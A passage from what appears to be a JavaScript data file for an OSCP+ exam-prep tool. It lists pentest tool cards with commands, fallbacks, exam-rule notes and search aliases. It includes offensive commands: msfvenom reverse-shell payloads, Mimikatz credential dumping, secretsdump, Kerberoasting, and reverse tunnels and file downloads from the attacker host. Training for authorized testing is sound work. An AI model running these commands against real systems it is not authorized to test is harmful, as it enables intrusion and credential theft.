 {keys:['bloodyAD'],name:'BloodyAD',version:'2.5.5',verified:'2026-09-06',note:'Conditional ACL helper: read/backup before minimum reversible changes.'}
];
const FALLBACK_LADDERS=[
 ['SMB auth / shares','nxc smb → smbclient → rpcclient / Impacket','Separate authentication from authorization.'],
 ['WinRM','nxc winrm → evil-winrm → PowerShell remoting / evil-winrm-py','If creds work elsewhere, check remote-management authorization.'],
 ['RDP','nxc rdp → xfreerdp / xfreerdp3','Validation failure and GUI logon authorization are different questions.'],
 ['LDAP','nxc ldap → ldapsearch → targeted Impacket/PowerView query','Fix DNS/base DN/auth context first.'],
 ['Kerberos','Impacket → Rubeus from Windows context → DNS/time/KDC checks','Clock/DNS failures are environment failures, not attack-path disproval.'],
 ['Web content','feroxbuster → ffuf/gobuster → curl/manual source/robots','Do not let one discovery tool erase application evidence.'],
 ['Pivot','Ligolo-ng → Chisel → SSH forwarding → Socat for one TCP path','Prove pivot-host reachability and route first.'],
 ['File transfer','Python HTTP server → curl/wget → WinRM transfer','Prove network reachability before changing payloads.']
];

/* Curated for exam-day questions, not for collecting tools. Commands are
   conservative starting points; placeholders must be replaced. */
const ta=(id,name,category,tier,trigger,command,fallback,rule='')=>({id,name,category,tier,trigger,command,fallback,rule});
const TOOL_ARSENAL=[
 ta('nmap','Nmap','Discovery','core','Every target: establish TCP/UDP surface, then run focused scripts/versioning.','sudo nmap -Pn -n -p- --min-rate 1000 -oA scans/tcp-all $IP\nsudo nmap -Pn -n -sC -sV -p $PORTS -oA scans/tcp-detail $IP','Verify VPN/route with ping, ip route and tcpdump; retry a small port set without aggressive timing.'),
 ta('autorecon','AutoRecon','Discovery','conditional','Background coverage after manual high-signal enumeration has started.','sudo autorecon $IP --single-target --output scans/autorecon','Nmap plus explicit service commands. Read every result before launching more scans.','Allowed-style enumeration only; inspect its configured scanners and do not let automation choose exploitation.'),
 ta('tcpdump','tcpdump','Discovery','core','A service, callback or tunnel behaves differently than expected.','sudo tcpdump -ni tun0 host $IP','Wireshark or tshark. Confirm packets leave, return, and use the expected interface.'),
 ta('wireshark','Wireshark / tshark','Discovery','core','Protocol detail matters: redirects, retransmits, DNS, SMB, Kerberos or callbacks.','tshark -ni tun0 -f "host $IP"','tcpdump for a fast CLI proof.'),
 ta('masscan','Masscan','Discovery','conditional','Only a justified larger approved range where Nmap timing is the bottleneck.','sudo masscan $CIDR -p1-65535 --rate 1000 -oL scans/masscan.txt','Nmap full-port scan. Validate every reported port with Nmap.','Do not treat high-speed discovery as a vulnerability scan; keep rate/scope conservative.'),

 ta('curl','curl','Web','core','Inspect raw responses, methods, headers, cookies, redirects and APIs.','curl -iskL --path-as-is http://$IP/','Burp Community repeater, wget or a browser.'),
 ta('openssl','OpenSSL s_client','Web','core','TLS certificate names, SNI or a raw TLS service needs validation.','openssl s_client -connect $IP:443 -servername $HOST </dev/null','Nmap ssl-cert/ssl-enum-ciphers or curl -vk.'),
 ta('whatweb','WhatWeb','Web','core','Fast technology fingerprint before content discovery.','whatweb -a 3 http://$IP | tee scans/whatweb.txt','curl headers/source plus browser devtools.'),
 ta('feroxbuster','Feroxbuster','Web','core','Recursive web content discovery, especially nested applications.','feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,asp,aspx,jsp,html,txt,bak -o scans/ferox.txt','ffuf or Gobuster; manually inspect robots.txt, sitemap.xml and source.'),
 ta('ffuf','FFUF','Web','core','Content, vhost, parameter or value fuzzing with precise response filters.','ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -ac -of md -o scans/ffuf.md','Feroxbuster, Gobuster or wfuzz. Calibrate wildcard/soft-404 behavior first.'),
 ta('gobuster','Gobuster','Web','core','Simple directory, DNS or vhost enumeration with predictable output.','gobuster dir -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html -o scans/gobuster.txt','Feroxbuster or FFUF.'),
 ta('arjun','Arjun','Web','conditional','A dynamic endpoint works but parameter names are unknown.','arjun -u http://$IP/endpoint -oT scans/arjun.txt','FFUF parameter-name wordlist, source review and Burp requests.','Parameter discovery only; manually validate each result.'),
 ta('nikto','Nikto','Web','core','Fast web-server misconfiguration/default-file sweep after manual fingerprinting.','nikto -h http://$IP -output scans/nikto.txt','Nmap HTTP NSE, curl and content discovery.','OffSec explicitly lists Nikto as an allowed example; still inspect plugins/output and validate manually.'),
 ta('wpscan','WPScan','Web','conditional','WordPress is confirmed and versions/users/plugins need enumeration.','wpscan --url http://$HOST/ --enumerate u,ap,at --plugins-detection mixed -o scans/wpscan.txt','Manual wp-content/wp-json inspection, curl and searchsploit.','Do not use password-attack or automatic exploitation features without an explicit rule/scope decision.'),
 ta('burp','Burp Suite Community','Web','core','Manual request editing, replay, encoding, session and authorization testing.','burpsuite','curl or Caido only if the edition/features comply with current exam rules.','Use Burp Free/Community. Burp Pro is prohibited by the current guide.'),
 ta('git-dumper','git-dumper','Web','sensitive','/.git/HEAD or Git objects are exposed AND reconstructing the source is necessary to compromise this target.','git-dumper http://$IP/.git/ loot/git-repo','First confirm exposure with curl; inspect only what is necessary, then delete the local recovered copy after the objective.','Current OSCP+ guidance forbids downloading exam files/apps/source locally unless necessary to compromise the target.'),
 ta('davtest','davtest / cadaver','Web','conditional','WebDAV methods or DAV headers are exposed.','davtest -url http://$IP/\ncadaver http://$IP/','curl -X OPTIONS/PUT/MOVE and manual verification.'),
 ta('cewl','CeWL','Web','conditional','Target-specific words would improve a small, justified wordlist.','cewl -d 2 -m 5 -w loot/cewl.txt http://$IP/','Manually build words from names, source, docs and metadata.','Wordlist generation is not authorization to brute-force accounts.'),
 ta('jwt-tool','jwt_tool','Web','conditional','A JWT is present and claims/algorithm/key handling need manual validation.','python3 jwt_tool.py $TOKEN -t http://$IP/api -rh "Authorization: Bearer $TOKEN"','Decode locally with base64url; edit/replay in Burp Community.','Avoid automated attack modes; prove one exact verification flaw manually.'),

 ta('nxc','NetExec / nxc','SMB and Auth','core','Validate credentials and enumerate protocol-specific access without assuming admin rights.','nxc smb $IP -u "$USER" -p "$PASS" --shares','smbclient/rpcclient for SMB; native/Impacket client for the exact protocol.'),
 ta('smbclient','smbclient','SMB and Auth','core','List, browse and transfer files from SMB shares.','smbclient -L //$IP/ -N\nsmbclient //$IP/$SHARE -U "$DOMAIN/$USER"  # password prompt','smbmap, mount.cifs or NetExec.'),
 ta('smbclient-ng','smbclient-ng','SMB and Auth','conditional','A readable share is large/deep and faster interactive tree/recursive retrieval would save time.','smbclient-ng -h','smbclient recurse/prompt off/mget, smbmap, NetExec or Impacket smbclient.','Confirm the installed command name/syntax with -h first; use only on already-authorized shares and download only files necessary for the objective.'),
 ta('smbmap','SMBMap','SMB and Auth','core','Quickly map share permissions and recursively inspect an accessible share.','smbmap -H $IP -u "$USER" -p "$PASS" -d "$DOMAIN"','smbclient plus rpcclient.'),
 ta('enum4linux-ng','enum4linux-ng','SMB and Auth','core','Null/guest/credentialed SMB-RPC enumeration with structured output.','enum4linux-ng -A $IP -oA scans/enum4linux-ng','smbclient, rpcclient, NetExec and ldapsearch.'),
 ta('rpcclient','rpcclient','SMB and Auth','core','Manual RPC users, groups, policy, SIDs and domain information.','rpcclient -U "$DOMAIN/$USER%$PASS" $IP','enum4linux-ng or NetExec; use one query at a time to isolate failures.'),
 ta('manspider','MANSPIDER','SMB and Auth','conditional','Several readable shares require filename/content triage for secrets.','manspider $IP -u "$USER" -p "$PASS" -d "$DOMAIN" -f passw user config xml ini txt','smbclient recursive listing/download and local rg search.','Constrain hosts, shares, patterns and output; manually review hits.'),

 ta('ldapsearch','ldapsearch','Active Directory','core','Discover naming contexts or perform exact LDAP object/attribute queries.','ldapsearch -x -H ldap://$DC_IP -s base namingContexts\nldapsearch -x -H ldap://$DC_IP -D "$USER@$DOMAIN" -W -b "$BASE_DN" "(objectClass=user)" sAMAccountName','NetExec LDAP, ldeep or PowerView.'),
 ta('ldeep','ldeep','Active Directory','conditional','Credentialed LDAP enumeration needs readable, focused output.','ldeep ldap -u "$USER" -p "$PASS" -d "$DOMAIN" -s ldap://$DC_IP users','ldapsearch or NetExec LDAP; confirm the installed ldeep help because syntax can drift.'),
 ta('username-anarchy','Username Anarchy','Active Directory','conditional','Real employee/full names are known but the domain username convention is not.','./username-anarchy --input-file names.txt > username_candidates.txt','Use the built-in AD username generator first; manually generate a few first.last / flast / firstl forms if needed, then validate the smallest list with Kerberos/LDAP/RPC.','Generation is offline and safe; validation can affect accounts. Keep the candidate list evidence-based and review lockout policy before any password testing.'),
 ta('kerbrute','Kerbrute','Active Directory','sensitive','Validate a known user list or carefully test one password after policy review.','kerbrute userenum -d $DOMAIN users.txt --dc $DC_IP -o loot/valid-users.txt','GetNPUsers/LDAP/RPC enumeration.','Failed pre-authentication can lock accounts. Review policy, use small lists, and avoid uncontrolled spraying.'),
 ta('bloodhound','BloodHound CE + collector','Active Directory','core','Map relationships after obtaining domain credentials; re-collect after new identities.','bloodhound-ce-python -d $DOMAIN -u "$USER" -p "$PASS" -ns $DC_IP -c All --zip\nsudo bloodhound-start','RustHound-CE or SharpHound as collector alternatives; ldapsearch/PowerView/manual ACL checks for manual validation.','A graph edge is a hypothesis; validate the exact ACE, object, prerequisite and action.'),
 ta('certipy','Certipy-AD','Active Directory','conditional','AD CS is present or certificate services/templates are suspected.','certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -enabled -vulnerable -stdout','certutil/PowerView/manual LDAP template and CA checks.','Prove enrollment rights and exact CA/template settings before any modifying/request action.'),
 ta('impacket-kerberos','Impacket Kerberos helpers','Active Directory','core','AS-REP, Kerberoast, tickets, S4U or ticket conversion with exact prerequisites.','impacket-GetNPUsers "$DOMAIN/" -dc-ip $DC_IP -usersfile users.txt -no-pass\nimpacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip $DC_IP -request  # password prompt','Rubeus from Windows; fix DNS/time/domain format before changing tools.'),
 ta('impacket-remote','Impacket remote access','Active Directory','core','Administrative-capable credentials need a documented remote shell method.','impacket-wmiexec "$DOMAIN/$USER@$IP"  # password prompt','psexec, smbexec, atexec, evil-winrm or native PowerShell remoting.'),
 ta('impacket-secretsdump','Impacket secretsdump','Active Directory','conditional','Local admin/DC-equivalent access or offline SAM/SYSTEM hives are proven.','impacket-secretsdump -sam SAM -system SYSTEM LOCAL','reg save plus secretsdump, Mimikatz or manual DPAPI path.','Use only after proving the required privilege and document what was accessed.'),
 ta('impacket-smbclient','Impacket SMB client','Active Directory','conditional','Samba smbclient behavior differs, Kerberos/DFS matters, or recursive retrieval is justified.','impacket-smbclient "$DOMAIN/$USER@$IP"  # password prompt','smbclient, smbmap or NetExec share enumeration.','List first. Download only files necessary for the objective; current 0.13.1 adds improved listings, DFS support and recursive rget.'),
 ta('impacket-dpapidump','Impacket dpapidump','Active Directory','conditional','Remote administrative/SYSTEM-equivalent access is proven and DPAPI user material or SCCM client secrets are necessary for the path.','impacket-dpapidump -creds -dc-ip "$DC_IP" "$DOMAIN/$USER@$TARGET_HOST"  # password prompt','Manual DPAPI collection/decryption, secretsdump, Mimikatz or application-specific config.','Privileged, remote and late-stage. Scope collection to one target/purpose; -sccm is a separate explicit action, not a default.'),
 ta('bloodyad','BloodyAD','Active Directory','conditional','A validated LDAP ACL edge needs a focused read/write action.','bloodyAD -d $DOMAIN --host $DC_FQDN -u "$USER" -p "$PASS" get writable','Impacket dacledit/owneredit, PowerView or ldapmodify.','Read first, back up the original state, make the minimum change, and preserve rollback.'),
 ta('targetedkerberoast','targetedKerberoast','Active Directory','conditional','You can write a target user SPN and need a reversible Kerberoast path.','python3 targetedKerberoast.py -d $DOMAIN -u "$USER" -p "$PASS" --dc-ip $DC_IP --request-user $TARGET_USER','BloodyAD/PowerView to validate SPN write; restore the original SPN.','Requires a proven write edge. Back up and restore changed attributes.'),
 ta('pywhisker','pyWhisker','Active Directory','conditional','A validated write edge permits KeyCredentialLink / shadow credentials.','python3 pywhisker.py -d $DOMAIN -u "$USER" -p "$PASS" --target "$TARGET" --action list','Certipy shadow or manual LDAP read/backup.','List and back up before modification; exact PKINIT/Key Trust prerequisites must exist.'),
 ta('powerview','PowerView','Active Directory','core','Windows-side AD users, groups, sessions, ACLs and object validation.','Import-Module .\\PowerView.ps1; Get-DomainUser -Identity $env:USERNAME','LDAP, NetExec and BloodHound.'),
 ta('rubeus','Rubeus','Active Directory','core','Windows-side Kerberos ticket inventory, roasting, TGT requests, ticket injection and delegation validation when the useful context is on the Windows foothold.','klist\n.\\Rubeus.exe triage','Use the Rubeus material router for exact NTLM/AES/ticket/password/delegation paths; Impacket is usually cleaner from Kali. Fix DNS/time/FQDN before changing tools.','OffSec FAQ explicitly lists Rubeus as an allowed example; the exact feature/action must still comply with current exam restrictions.'),
 ta('responder','Responder analyze mode','Active Directory','sensitive','Observe name-resolution traffic without answering or poisoning.','sudo responder -I tun0 -A','tcpdump/Wireshark for passive observation.','Poisoning and spoofing are explicitly prohibited. Analyze mode only does not authorize active responses.'),
 ta('coercer','Coercer / PetitPotam family','Active Directory','sensitive','Only after an exact coercion/relay hypothesis and rule review.','coercer -h','Manual RPC exposure checks and architecture review.','Coercion/relay workflows can cross rule boundaries; do not run by default and never combine with spoofing/poisoning.'),

 ta('evil-winrm','Evil-WinRM','Remote Access','core','WinRM credentials are valid and the user is authorized for remote management.','evil-winrm -i $IP -u "$USER" -p "$PASS"','PowerShell Core/PSSession, NetExec WinRM validation or WMI/SMB execution if admin.'),
 ta('freerdp','FreeRDP','Remote Access','core','RDP is reachable and GUI logon rights need validation.','xfreerdp /v:$IP /u:"$DOMAIN\\$USER" /p:"$PASS" /cert:ignore +clipboard','xfreerdp3 or rdesktop; distinguish valid auth from logon authorization.'),
 ta('ssh','OpenSSH','Remote Access','core','SSH credentials/key or forwarding capability exists.','ssh -i id_rsa -o IdentitiesOnly=yes $USER@$IP','Password auth, ProxyJump or plink on Windows.'),

 ta('dns','dig / dnsrecon','Services','core','DNS/53 is open or domain/vhost discovery depends on records.','dig @$IP $DOMAIN ANY\ndig @$IP $DOMAIN AXFR','host/nslookup and Nmap DNS scripts.'),
 ta('snmp','snmpwalk / onesixtyone','Services','core','UDP/161 is open or SNMP is suspected.','onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt $IP\nsnmpwalk -v2c -c public $IP 1','snmp-check or targeted OID queries.'),
 ta('nfs','showmount / rpcinfo','Services','core','RPC/NFS ports are open.','rpcinfo -p $IP\nshowmount -e $IP','Nmap nfs-* scripts; mount read-only first.'),
 ta('smtp','smtp-user-enum / swaks','Services','conditional','SMTP banner/capabilities suggest user enumeration or mail relay/functionality testing.','smtp-user-enum -M VRFY -U users.txt -t $IP\nswaks --to user@$DOMAIN --server $IP','telnet/nc manual SMTP dialogue and Nmap smtp-* scripts.','Keep recipient list and actions in scope; do not send external mail.'),
 ta('ftp','FTP / lftp','Services','core','FTP is open: test anonymous, permissions, passive mode and exposed files.','ftp $IP\nlftp -u anonymous,anonymous $IP','curl ftp://$IP/ or Nmap ftp-* scripts.'),
 ta('redis','redis-cli','Services','conditional','Redis is exposed locally/remotely; test authentication/config safely.','redis-cli -h $IP -p 6379 INFO','nc/manual RESP and Nmap redis-info.','Do not write persistence/config until a specific primitive and rollback are understood.'),
 ta('mysql','MySQL / MariaDB client','Services','core','3306 or recovered DB credentials.','mysql -h $IP -u "$USER" -p','Nmap mysql-* scripts or application config/source review.'),
 ta('postgres','psql','Services','core','5432 or recovered PostgreSQL credentials.','PGPASSWORD="$PASS" psql -h $IP -U "$USER" -d postgres','Nmap pgsql-brute only with policy/scope care; inspect application config.'),
 ta('mssql','Impacket mssqlclient','Services','core','1433 or recovered SQL Server credentials; Windows auth/context matters.','impacket-mssqlclient "$DOMAIN/$USER@$IP" -windows-auth  # password prompt','sqsh/sqlcmd or NetExec MSSQL.'),
 ta('mongo','mongosh','Services','conditional','MongoDB is reachable or credentials/config are recovered.','mongosh --host "$IP" -u "$USER" --authenticationDatabase admin -p  # password prompt','mongo legacy client, curl only for HTTP status endpoints, or application connection strings.'),
 ta('oracle','ODAT / sqlplus','Services','conditional','Oracle listener/database is confirmed.','odat.py sidguesser -s $IP -p 1521','tnscmd10g, sqlplus and Nmap oracle-* scripts.','Start with enumeration; avoid broad password guessing and unsafe modules.'),
 ta('grpcurl','grpcurl','Services','conditional','HTTP/2 or gRPC is confirmed; reflection/protos may expose callable methods.','grpcurl -plaintext $IP:$PORT list','Burp/curl with known proto or application source review.'),

 ta('searchsploit','SearchSploit','Exploit Research','core','A precise product/version/component is known.','searchsploit -w "$PRODUCT $VERSION"\nsearchsploit -m $EDB_ID','Exploit-DB/GitHub/vendor advisory search; preserve source URL and original hash.'),
 ta('msfvenom','msfvenom','Exploit Research','core','Generate a payload with a documented command and correct architecture/format.','msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o shell.exe','Manual shellcode/compiler or Nishang/powercat for a justified context.','msfvenom is allowed across targets; Meterpreter remains restricted to the selected Metasploit target.'),
 ta('metasploit','Metasploit Framework','Exploit Research','sensitive','Only after consciously locking Metasploit to one selected target.','msfconsole -q','Manual PoC, searchsploit and a normal listener.','One target only; the lock begins even if use/check fails. Never pivot with Metasploit. Multi/handler is allowed broadly, but Meterpreter is not.'),
 ta('gdb','GDB / checksec','Exploit Research','conditional','A local binary, crash or custom program needs architecture/protection/debug analysis.','file ./binary; checksec --file=./binary; gdb -q ./binary','readelf, objdump, strings, ldd, strace and ltrace.'),

 ta('hashid','hashid / hash-identifier','Credentials','core','Identify an unknown hash before selecting a cracking mode.','hashid -m hashes.txt','hash-identifier plus contextual length/prefix analysis.'),
 ta('hashcat','Hashcat','Credentials','core','A recoverable offline hash and correct mode are known.','hashcat -m $MODE hashes.txt /usr/share/wordlists/rockyou.txt --status','John the Ripper; confirm parsing/mode with one known sample.'),
 ta('john','John + *2john','Credentials','core','Convert and crack archives, SSH keys, KeePass, Office, PDFs or Unix hashes.','zip2john archive.zip > hash.txt; john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt','Hashcat after conversion; use john --show to verify.'),
 ta('hydra','Hydra / Medusa','Credentials','sensitive','A small, justified online credential test after policy/lockout review.','hydra -l "$USER" -P shortlist.txt -t 2 -f $IP ssh','Manual login, NetExec protocol auth or Kerbrute for a precise AD case.','Online failures may lock accounts or destabilize services. Prefer credential reuse and tiny lists.'),

 ta('linpeas','LinPEAS','Linux PrivEsc','core','After a Linux shell: broad enumeration saved for review.','./linpeas.sh -a | tee linpeas.txt','lse.sh, LinEnum and manual checks. Read the saved output; colors are not proof.'),
 ta('pspy','pspy','Linux PrivEsc','core','Observe processes/cron/jobs without root, especially writable dependencies.','./pspy64 -pf -i 1000 | tee pspy.txt','ps --forest loops, systemctl list-timers, cron files and inotify tools.'),
 ta('lse','Linux Smart Enumeration / lse.sh','Linux PrivEsc','core','A quieter second opinion or LinPEAS is unavailable.','./lse.sh -l 2 | tee lse.txt','Manual sudo/SUID/capabilities/services/cron/container checks.'),
 ta('les','Linux Exploit Suggester','Linux PrivEsc','last','Manual configuration paths are exhausted and exact kernel/package data is known.','./linux-exploit-suggester.sh | tee les.txt','Vendor security tracker, package revision and manual prerequisite checks.','Suggestions are hypotheses. Kernel exploits are crash-prone and last resort.'),
 ta('gtfobins','GTFOBins + manual inspection','Linux PrivEsc','core','sudo -l, SUID/SGID, capabilities or writable privileged execution is found.','sudo -l; find / -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null','man pages, strings/strace/ltrace and local documentation.','Match the exact permission/context; GTFOBins entries are not automatic vulnerabilities.'),

 ta('privesccheck','PrivescCheck','Windows PrivEsc','core','First Windows post-shell automated pass; save and read output.','Import-Module .\\PrivescCheck.ps1; Invoke-PrivescCheck | Tee-Object privesccheck.txt','winPEAS plus manual privileges/services/tasks/registry checks.'),
 ta('winpeas','winPEAS','Windows PrivEsc','core','Broad Windows enumeration after baseline; preserve output.','.\\winPEASx64.exe | Tee-Object winpeas.txt','PrivescCheck, Seatbelt and manual validation.'),
 ta('seatbelt','Seatbelt','Windows PrivEsc','core','Complementary host/user/config/credential collection.','.\\Seatbelt.exe -group=all > seatbelt.txt','SharpUp/PowerUp and native PowerShell/WMI queries.'),
 ta('sharpup','SharpUp / PowerUp','Windows PrivEsc','core','Focused service, path, installer, autorun and configuration checks.','.\\SharpUp.exe audit\nImport-Module .\\PowerUp.ps1; Invoke-AllChecks','sc.exe, Get-CimInstance, icacls and registry queries.'),
 ta('accesschk','AccessChk / Sysinternals','Windows PrivEsc','core','Confirm exact permissions on a service, binary, directory, registry key or process.','.\\accesschk64.exe -accepteula -uwcqv "$USER" *','icacls, sc.exe sdshow, Get-Acl and whoami /priv.'),
 ta('sysinternals','Procmon / Process Explorer / TCPView','Windows PrivEsc','conditional','GUI access exists and runtime file/registry/process/listener behavior must be mapped.','procmon.exe /AcceptEula','Process Monitor filters, tasklist /svc, netstat -ano and Get-Process/Get-NetTCPConnection.'),
 ta('watson','Watson','Windows PrivEsc','last','Build/patch triage after configuration paths are exhausted.','.\\Watson.exe | Tee-Object watson.txt','systeminfo/hotfix queries plus manual advisory prerequisite validation.','Patch suggestions are not proof; kernel/driver paths remain last resort.'),
 ta('mimikatz','Mimikatz','Windows PrivEsc','conditional','Privilege and credential context is proven; specific local credential material is needed.','.\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit','SharpDPAPI, cmdkey, vaultcmd, DPAPI files or secretsdump.','OffSec lists Mimikatz as allowed, but access only necessary scoped material and document privilege.'),
 ta('sharpdpapi','SharpDPAPI','Windows PrivEsc','conditional','DPAPI blobs/credentials are found and the required user/domain key context exists.','.\\SharpDPAPI.exe credentials','Mimikatz dpapi, browser/file inspection and masterkey validation.'),

 ta('ligolo','Ligolo-ng','Pivoting','core','A foothold reaches an internal subnet that Kali cannot route to.','sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601\n.\\agent.exe -connect $LHOST:11601 -accept-fingerprint $FINGERPRINT','Chisel or SSH forwarding. Prove pivot-host reachability before adding routes.'),
 ta('chisel','Chisel','Pivoting','core','Need a SOCKS or single reverse tunnel and Ligolo is unsuitable.','chisel server --reverse --port 8000\nchisel client $LHOST:8000 R:socks','SSH -D/-L/-R or Socat.'),
 ta('ssh-forward','SSH forwarding / ProxyJump','Pivoting','core','SSH access exists and stable native forwarding is sufficient.','ssh -N -D 1080 $USER@$PIVOT\nssh -J $USER@$PIVOT $USER@$INTERNAL','Chisel/Ligolo; use -L for one service and -R for reverse reachability.'),
 ta('proxychains','proxychains4','Pivoting','core','A SOCKS proxy exists and a TCP client needs to traverse it.','proxychains4 -q nmap -sT -Pn -n -p $PORTS $INTERNAL_IP','Use tool-native proxy support or Ligolo TUN routing. No SYN/UDP through ordinary SOCKS.'),
 ta('socat','Socat','Pivoting','core','One TCP/UDP relay, listener or PTY is needed.','socat TCP-LISTEN:$LPORT,fork,reuseaddr TCP:$INTERNAL_IP:$RPORT','ncat, SSH forwarding or Chisel.'),

 ta('http-transfer','Python HTTP / uploadserver','File Transfer','core','Serve tools or receive a necessary file over HTTP.','python3 -m http.server 8000 --directory tools\npython3 -m uploadserver 8000','curl/wget/IWR, SMB or SCP. Bind only the intended interface when possible.'),
 ta('smbserver','Impacket smbserver','File Transfer','core','Windows can reach attacker SMB and HTTP is blocked/awkward.','sudo impacket-smbserver share $(pwd) -smb2support','WebDAV, HTTP or Evil-WinRM upload/download.'),
 ta('native-transfer','Native curl/wget/IWR/certutil','File Transfer','core','Use target-native download methods before adding another tool.','curl http://$LHOST:8000/file -o file\nwget http://$LHOST:8000/file\nInvoke-WebRequest http://$LHOST:8000/file -OutFile file','certutil -urlcache, bitsadmin, PowerShell byte arrays or SMB.'),
 ta('scp','scp / sftp','File Transfer','core','SSH is available and encrypted transfer is simplest.','scp ./file $USER@$IP:/tmp/file','sftp, rsync-over-SSH or HTTP.'),

 ta('shell-upgrade','script / Python PTY','Shell Handling','core','A Unix reverse shell lacks job control, TTY or sane terminal behavior.','python3 -c "import pty; pty.spawn(\'/bin/bash\')"\nscript -qc /bin/bash /dev/null','socat PTY, rlwrap on the listener, then stty rows/cols.'),
 ta('listeners','rlwrap / nc / ncat','Shell Handling','core','Receive a basic callback with predictable logging/line editing.','rlwrap -cAr nc -lvnp $LPORT\nrlwrap -cAr ncat -lvnp $LPORT --keep-open','socat or an allowed multi/handler without Meterpreter on non-selected targets.')
];

/* Situation aliases (21 Dec 2026, user: exam time par tool ka naam yaad
   nahi rahega) — Best Tools search matches the problem in the
   candidate's head, not only the tool name. Keep 3-6 specific
   phrases per card; generic words that match half the arsenal
   do not belong here. Additions carry their own `find` list in
   src/data/tooling-2026.json. */
const TOOL_FIND={
 'nmap':['port scan','open ports','which ports','service scan','scan target','udp scan'],
 'autorecon':['auto scan','automatic enumeration','scan everything','background scan'],
 'tcpdump':['packets not reaching','traffic capture','callback not coming','sniff traffic','no response debug'],
 'wireshark':['packet analysis','protocol debug','capture traffic gui','dns smb kerberos packets'],
 'masscan':['fast port scan','many hosts scan','range scan','65535 ports fast'],
 'curl':['raw http request','headers check','redirect check','api request','http response'],
 'openssl':['tls certificate','ssl cert names','sni check','certificate hostname'],
 'whatweb':['technology fingerprint','what cms','framework detect','web stack'],
 'feroxbuster':['directory brute force','hidden folders','recursive directories','web paths','find pages'],
 'ffuf':['fuzz parameter','vhost fuzz','hidden parameter value','directory fuzz','subdomain fuzz'],
 'gobuster':['directory enumeration','dns brute','vhost brute','find folders simple'],
 'arjun':['unknown parameter','parameter names','hidden params','endpoint parameters'],
 'nikto':['web server misconfiguration','default files','server sweep','old cgi files'],
 'wpscan':['wordpress users','wordpress plugins','wp version','wordpress theme'],
 'burp':['intercept request','edit request','replay request','proxy browser','session test'],
 'git-dumper':['exposed git','git folder download','source code leak','git objects'],
 'davtest':['webdav upload','dav methods','put file webdav','cadaver','webdav client','upload shell webdav'],
 'cewl':['custom wordlist','words from website','target wordlist','password list from site'],
 'jwt-tool':['jwt token','token claims','alg none','jwt crack','bearer token'],
 'nxc':['validate credentials','password works where','smb login check','spray check','auth test','get-desc-users','user description password','ldap description','machineaccountquota'],
 'smbclient':['browse share','download share file','list shares','smb files','anonymous share'],
 'smbclient-ng':['big share browse','share tree','fast share download','recursive share'],
 'smbmap':['share permissions','which share readable','share access map','writable share'],
 'enum4linux-ng':['smb rpc enum','null session enum','users groups shares','anonymous smb'],
 'rpcclient':['rpc users','domain users list','password policy','sid lookup','groups rpc'],
 'manspider':['search shares secrets','share keyword search','files in shares','spider shares'],
 'ldapsearch':['ldap query','domain users ldap','naming context','ldap attributes','base dn'],
 'ldeep':['ldap enum readable','domain users groups ldap','focused ldap'],
 'username-anarchy':['username format','employee names to usernames','first last username','guess username'],
 'kerbrute':['valid usernames','user enumeration kerberos','spray one password','check users exist'],
 'bloodhound':['attack path graph','who can reach domain admin','acl path','shortest path','ad graph'],
 'certipy':['certificate template','esc1','adcs abuse','cert enrollment','ca template'],
 'impacket-kerberos':['kerberoast','asrep roast','spn ticket','getuserspns','preauth disabled'],
 'impacket-remote':['remote shell admin','wmiexec','psexec shell','admin credential shell'],
 'impacket-secretsdump':['dump hashes','sam system hive','ntds dump','dcsync','local hashes'],
 'impacket-smbclient':['smb kerberos','dfs share','recursive get share','smbclient failing'],
 'impacket-dpapidump':['dpapi master key','sccm secrets','remote dpapi admin'],
 'bloodyad':['acl abuse ldap','genericall','write dacl','reset password ldap','add group member'],
 'targetedkerberoast':['write spn','set spn roast','targeted kerberoast','spn write'],
 'pywhisker':['shadow credentials','keycredentiallink','write credential link','pkinit'],
 'powerview':['domain users windows','group members','sessions acl','get domain user','who logged in'],
 'rubeus':['kerberos ticket windows','tgt request','ticket injection','roast windows','delegation ticket'],
 'responder':['llmnr poison','nbns capture','ntlm capture listen','name resolution'],
 'coercer':['force authentication','petitpotam','coerce dc','relay coercion'],
 'evil-winrm':['winrm shell','5985 shell','powershell remote shell','windows remote login'],
 'freerdp':['rdp login','3389 desktop','remote desktop gui','rdp check'],
 'ssh':['ssh login','key login','22 shell','ssh key'],
 'dns':['zone transfer','axfr','dns records','subdomain records','53 open'],
 'snmp':['161 udp','community string','snmpwalk','device info snmp'],
 'nfs':['nfs share','mount share','no root squash','2049','export list'],
 'smtp':['mail users','vrfy user','send mail test','25 open','relay mail'],
 'ftp':['anonymous ftp','21 open','ftp files','upload ftp'],
 'redis':['6379','redis no auth','redis keys','cache server'],
 'mysql':['3306','database login mysql','mariadb shell'],
 'postgres':['5432','postgresql login','psql shell'],
 'mssql':['1433','sql server login','xp cmdshell','mssql shell'],
 'mongo':['27017','mongodb no auth','mongo collections'],
 'oracle':['1521','oracle sid','tns listener','oracle database'],
 'grpcurl':['grpc methods','http2 api','protobuf service','reflection grpc'],
 'searchsploit':['exploit search','known vulnerability','cve poc','version exploit','exploit db'],
 'msfvenom':['generate payload','reverse shell exe','shellcode','payload format'],
 'metasploit':['msfconsole','exploit module','one target metasploit','handler'],
 'gdb':['debug binary','crash analysis','checksec','binary protections','reverse binary'],
 'hashid':['identify hash','which hash type','hash format','unknown hash'],
 'hashcat':['crack hash','gpu crack','rockyou hash','hash mode','password from hash'],
 'john':['crack zip','ssh key crack','keepass crack','office crack','pdf password','archive password'],
 'hydra':['online brute force','login brute','password guessing','ssh brute'],
 'linpeas':['linux privesc enum','root path linux','sudo suid check all','linux enumeration script'],
 'pspy':['cron process watch','scheduled job linux','process monitoring no root','watch cron'],
 'lse':['linux privesc quiet','second opinion privesc','smart enumeration linux'],
